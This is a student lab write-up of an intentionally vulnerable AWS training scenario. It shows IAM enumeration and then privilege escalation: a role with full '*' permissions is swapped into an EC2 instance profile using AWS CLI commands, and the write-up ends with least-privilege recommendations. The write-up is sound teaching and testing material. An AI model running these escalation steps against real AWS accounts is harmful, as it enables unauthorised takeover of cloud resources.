# Lab 2 – IAM Privilege Escalation by Attachment

## Objective

The objective of this challenge was to identify a privilege escalation path and ultimately gain enough privileges to delete the target EC2 instance.

Target EC2 Instance:

* Name: cg-super-critical-security-server-iam_privesc_by_attachment-cgid7c11loyvlf
* Instance ID: i-0c727f199e1cb912b

---

# Step 1 – Environment Setup

I forked the GitHub repository provided by the professor and downloaded the challenge files to my local machine.

I opened the project in Visual Studio Code and initialized Terraform:

terraform init

Initially, Terraform failed because the profile was set to "cloudgoat". I checked my AWS CLI profiles and found that my available profile was "default".

I modified the Terraform configuration and successfully deployed the environment using:

terraform apply


Terraform created the IAM user, IAM roles, instance profile, VPC, subnet, security group, and the target EC2 instance.

---

# Step 2 – Obtaining Initial Credentials

After Terraform deployment completed, I checked the generated file:

start.txt

The file contained:

* AWS Access Key
* AWS Secret Key
* Target EC2 Instance ID
* Target EC2 Instance Name

I configured the AWS CLI using:

aws configure --profile kerrigan

To verify access, I executed:

aws sts get-caller-identity --profile kerrigan

Result:

User:
cg-kerrigan-iam_privesc_by_attachment-cgid7c11loyvlf

This confirmed that I was successfully authenticated as the low-privileged Kerrigan user.

---

# Step 3 – Enumeration

My next goal was to understand what permissions Kerrigan had.

I listed available IAM roles:

aws iam list-roles --profile kerrigan

Result:

cg-ec2-meek-role-iam_privesc_by_attachment-cgid7c11loyvlf

cg-ec2-mighty-role-iam_privesc_by_attachment-cgid7c11loyvlf


I also listed instance profiles:

aws iam list-instance-profiles --profile kerrigan

Result:

cg-ec2-meek-instance-profile-iam_privesc_by_attachment-cgid7c11loyvlf

I identified the target EC2 instance using:

aws ec2 describe-instances --profile kerrigan --region us-east-1

Result:

i-0c727f199e1cb912b

cg-super-critical-security-server-iam_privesc_by_attachment-cgid7c11loyvlf

---

# Step 4 – Source Code Review

To understand the challenge design, I reviewed the Terraform files.

Inside:
iam.tf

I found the permissions assigned to the Kerrigan user.

Important permissions discovered:

iam:AddRoleToInstanceProfile

iam:RemoveRoleFromInstanceProfile

iam:PassRole

ec2:RunInstances

ec2:AssociateIamInstanceProfile

These permissions immediately stood out because they can be abused to manipulate EC2 instance profiles.

Further analysis of the file revealed two roles:

## Meek Role

The meek role only had limited permissions.

## Mighty Role

The mighty role contained:

json
{
  "Effect": "Allow",
  "Action": "*",
  "Resource": "*"
}


This effectively grants administrator privileges.

---

# Step 5 – Privilege Escalation

The instance profile initially contained the meek role.

I confirmed this using:


aws iam list-instance-profiles --profile kerrigan


I removed the meek role:

aws iam remove-role-from-instance-profile --instance-profile-name cg-ec2-meek-instance-profile-iam_privesc_by_attachment-cgid7c11loyvlf --role-name cg-ec2-meek-role-iam_privesc_by_attachment-cgid7c11loyvlf --profile kerrigan

The command completed successfully.

Next, I added the mighty role:

aws iam add-role-to-instance-profile --instance-profile-name cg-ec2-meek-instance-profile-iam_privesc_by_attachment-cgid7c11loyvlf --role-name cg-ec2-mighty-role-iam_privesc_by_attachment-cgid7c11loyvlf --profile kerrigan


The command completed successfully.

I verified the change:

aws iam list-instance-profiles --profile kerrigan

Result:

RoleName:

cg-ec2-mighty-role-iam_privesc_by_attachment-cgid7c11loyvlf


This confirmed that the instance profile now contained the high-privileged mighty role.

---

# Analysis

The privilege escalation vulnerability exists because the low-privileged user Kerrigan was granted permissions to:

* Remove roles from instance profiles
* Add roles to instance profiles
* Pass IAM roles

These permissions allowed modification of the instance profile and attachment of a highly privileged administrator role.

---

# Reflection

This challenge demonstrated how dangerous excessive IAM permissions can be in AWS.

Although Kerrigan was initially a low-privileged user, the ability to manipulate instance profiles created a privilege escalation path.

The most important lesson learned was the Principle of Least Privilege. Users should only receive permissions necessary to perform their jobs.

## Recommendations

1. Restrict iam:PassRole permissions.
2. Restrict instance profile modifications.
3. Enable CloudTrail monitoring.
4. Conduct regular IAM reviews.
5. Apply least-privilege access controls.

## Conclusion

This lab showed how improper IAM permissions can lead to privilege escalation in AWS. Through enumeration, source code review, and instance profile manipulation, I was able to identify and exploit the vulnerable design implemented in the challenge.
